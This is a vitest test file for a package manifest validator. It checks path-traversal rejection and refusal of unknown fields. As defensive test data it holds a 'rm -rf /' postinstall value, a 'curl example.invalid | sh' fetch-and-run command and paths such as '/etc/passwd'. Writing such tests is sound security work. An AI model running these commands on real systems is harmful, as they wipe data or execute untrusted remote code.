import { describe, expect, it } from 'vitest';
import { isSafeRelativePath, validateManifest } from '../src/manifest.js';
import { at, fixtureManifest } from './fixture.js';

type Loose = Record<string, unknown>;
const clone = (): Loose => JSON.parse(JSON.stringify(fixtureManifest()));
const entries = (manifest: Loose): Loose[] => manifest['entries'] as Loose[];
const files = (entry: Loose): Loose[] => entry['files'] as Loose[];

describe('isSafeRelativePath', () => {
  it('accepts relative POSIX paths', () => {
    expect(isSafeRelativePath('card.css')).toBe(true);
    expect(isSafeRelativePath('internal/dom-guards.js')).toBe(true);
    expect(isSafeRelativePath('define/phone-input.d.ts')).toBe(true);
  });

  it.each([
    ['parent segments', '../escape.css'],
    ['nested parent segments', 'internal/../../escape.js'],
    ['dot segments', './card.css'],
    ['absolute paths', '/etc/passwd'],
    ['drive letters', 'C:/Windows/win.ini'],
    ['backslashes', 'internal\\ids.js'],
    ['empty segments', 'internal//ids.js'],
    ['upper case', 'Card.css'],
    ['spaces', 'my card.css'],
    ['empty strings', ''],
  ])('rejects %s', (_name, path) => {
    expect(isSafeRelativePath(path)).toBe(false);
  });
});

describe('validateManifest', () => {
  it('accepts the fixture', () => {
    expect(validateManifest(fixtureManifest())).toEqual([]);
  });

  it('rejects unknown fields, so a manifest cannot carry scripts', () => {
    const manifest = clone();
    at(entries(manifest), 1)['postinstall'] = 'rm -rf /';
    expect(validateManifest(manifest)).toContain('entries[1]: unknown field "postinstall"');

    const top = { ...clone(), scripts: { add: 'curl example.invalid | sh' } };
    expect(validateManifest(top)).toContain('manifest: unknown field "scripts"');
  });

  it('rejects unsafe file paths and targets', () => {
    const manifest = clone();
    const entry = at(entries(manifest), 1);
    at(files(entry), 0)['path'] = '../../outside.css';
    files(entry).push({ path: 'x.css', target: 'root', sha256: 'a'.repeat(64) });
    const problems = validateManifest(manifest);
    expect(problems).toContain('entries[1].files[0].path: must be a safe relative path');
    expect(problems).toContain('entries[1].files[1].target: must be "css" or "web"');
  });

  it('rejects unknown requirements, duplicates and other schemas', () => {
    const manifest = clone();
    const list = entries(manifest);
    at(list, 2)['requires'] = ['missing'];
    list.push(at(list, 1));
    const problems = validateManifest(manifest);
    expect(problems).toContain('card requires unknown entry "missing"');
    expect(problems).toContain('entry "button" is listed twice');
    expect(validateManifest({ ...clone(), schema: 2 })).toContain(
      'manifest.schema: this CLI reads schema 1 only',
    );
    expect(validateManifest(null)).toEqual(['manifest: must be an object']);
  });

  it('rejects bad hashes, docs paths and dependency names', () => {
    const manifest = clone();
    const entry = at(entries(manifest), 1);
    at(files(entry), 0)['sha256'] = 'abc';
    entry['docs'] = 'https://example.invalid/';
    entry['dependencies'] = { 'Bad Name': '1.0.0' };
    const problems = validateManifest(manifest);
    expect(problems).toContain('entries[1].files[0].sha256: invalid value');
    expect(problems).toContain('entries[1].docs: invalid value');
    expect(problems).toContain('entries[1].dependencies name "Bad Name": invalid value');
  });
});
